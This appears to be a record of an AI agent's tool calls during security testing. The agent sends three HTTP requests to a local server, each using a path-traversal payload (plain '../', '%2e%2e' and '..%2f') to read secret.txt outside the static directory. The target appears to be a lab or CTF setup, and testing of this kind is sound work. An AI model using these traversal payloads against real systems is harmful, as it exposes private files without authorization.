# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"traversal_dotdot","params":{"max-body-size":1024,"method":"GET","timeout":10,"url":"http://127.0.0.1:32922/static/../secret.txt"},"reason":"测试静态目录路径穿越读取 secret.txt","tool_name":"do_http_request"},{"identifier":"traversal_encoded","params":{"max-body-size":1024,"method":"GET","timeout":10,"url":"http://127.0.0.1:32922/static/%2e%2e/secret.txt"},"reason":"测试 URL 编码的路径穿越","tool_name":"do_http_request"},{"identifier":"traversal_encoded_slash","params":{"max-body-size":1024,"method":"GET","timeout":10,"url":"http://127.0.0.1:32922/static/..%2fsecret.txt"},"reason":"测试编码斜杠的路径穿越","tool_name":"do_http_request"}],"identifier":"test_static_traversal"}
```

